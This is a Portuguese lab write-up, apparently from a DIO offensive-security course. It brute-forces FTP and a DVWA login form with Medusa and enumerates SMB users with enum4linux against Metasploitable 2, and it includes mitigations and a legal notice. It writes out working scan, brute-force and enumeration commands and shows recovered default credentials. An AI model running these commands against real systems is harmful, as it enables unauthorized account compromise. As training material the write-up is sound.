# Simulado de Ataque de Força Bruta com Medusa e Kali Linux

Projeto prático desenvolvido durante o módulo de Segurança Ofensiva da DIO, com o objetivo de simular ataques de força bruta em um ambiente controlado, utilizando Kali Linux, Medusa, enum4linux e as máquinas vulneráveis Metasploitable 2 e DVWA.

## Objetivo

Compreender na prática como funcionam ataques de força bruta em diferentes serviços (FTP, formulário web e SMB), utilizando ferramentas de auditoria de segurança em um ambiente isolado e seguro, e propor medidas de mitigação para cada cenário.

## Ambiente utilizado

- **Máquina atacante:** Kali Linux (VirtualBox)
- **Máquina alvo:** Metasploitable 2 (VirtualBox)
- **Rede:** Host-only, isolada da internet, para garantir que os testes fiquem restritos ao ambiente de laboratório
- **Ferramentas:** `nmap`, `medusa`, `enum4linux`, `ping`

## Etapa 1 — Reconhecimento do ambiente

Antes de qualquer ataque, foi feito o reconhecimento da rede para confirmar a comunicação entre as VMs e identificar os serviços ativos no alvo.

```bash
ping -c 3 192.168.56.101
nmap -sV -p 21,22,80,445,139 192.168.56.101
```

O `ping` confirmou que o Kali conseguia alcançar o Metasploitable pela rede host-only. O `nmap` identificou os serviços abertos no alvo (FTP, SSH, HTTP, SMB e NetBIOS), que foram usados como base para os testes seguintes.

## Etapa 2 — Criação das wordlists

Foram criadas duas listas simples, de usuários e senhas, para alimentar os ataques de força bruta:

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

> **Observação:** usar aspas duplas (`"..."`) com `echo -e` no Kali, já que aspas simples (`'...'`) causam erro de "command not found" no `zsh`.

## Etapa 3 — Força bruta em FTP

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

**Resultado:** credencial válida encontrada com sucesso.

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

Isso evidenciou que o serviço FTP do Metasploitable aceita a credencial padrão `msfadmin:msfadmin`, sem nenhuma proteção contra tentativas repetidas de login.

## Etapa 4 — Automação de tentativas no formulário web (DVWA)

```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```

Esse comando testa automaticamente as combinações de usuário/senha diretamente no formulário de login do DVWA, usando a string `FAIL=Login failed` para identificar tentativas malsucedidas e diferenciá-las de um login válido.

## Etapa 5 — Enumeração de usuários via SMB

```bash
enum4linux 192.168.56.101
```

O `enum4linux` permitiu enumerar informações do domínio SMB do Metasploitable, incluindo nomes de usuários e grupos (ex: `METASPLOITABLE\voice`, `METASPLOITABLE\cdrom`) e seus respectivos SIDs. Essa etapa é importante porque, antes de um ataque de *password spraying*, é necessário descobrir quais usuários existem no sistema.

## Resultados obtidos

| Serviço | Ferramenta | Resultado |
|---|---|---|
| FTP | Medusa | Credencial `msfadmin:msfadmin` encontrada |
| Web (DVWA) | Medusa | Testes automatizados no formulário de login |
| SMB | enum4linux | Usuários e grupos do domínio enumerados |

## Principais aprendizados

- A importância de redes isoladas (*host-only*) para a prática segura de testes ofensivos.
- Diferença entre aspas simples e duplas no Bash/Zsh ao usar `echo -e`.
- Como montar o comando do Medusa para o módulo `http`, especificando página, campos do formulário e string de falha.
- Como a enumeração de usuários (SMB) é um passo anterior e necessário a um ataque de *password spraying*.
- Senhas fracas e padrão (como `msfadmin`) tornam qualquer serviço vulnerável a força bruta, mesmo sem falhas de código.

## Medidas de mitigação recomendadas

- Trocar credenciais padrão antes de colocar qualquer serviço em produção.
- Implementar bloqueio de conta após um número limitado de tentativas de login (*account lockout*).
- Usar autenticação multifator (MFA) sempre que possível.
- Monitorar e alertar sobre tentativas repetidas de login em curto intervalo de tempo.
- Restringir o acesso a serviços administrativos (FTP, SMB) apenas a redes internas ou VPN.

## Aviso legal

Este projeto foi realizado **exclusivamente em ambiente de laboratório controlado e isolado**, utilizando máquinas virtuais propositalmente vulneráveis (Metasploitable 2 e DVWA), como parte de um exercício educacional do curso da DIO. Técnicas de força bruta e enumeração **nunca devem ser aplicadas em sistemas ou redes sem autorização explícita**.

## Referências

- [Kali Linux – Site Oficial](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Medusa – Documentação](http://foofus.net/goons/jmk/medusa/medusa.html)
- [Nmap – Manual Oficial](https://nmap.org/book/man.html)
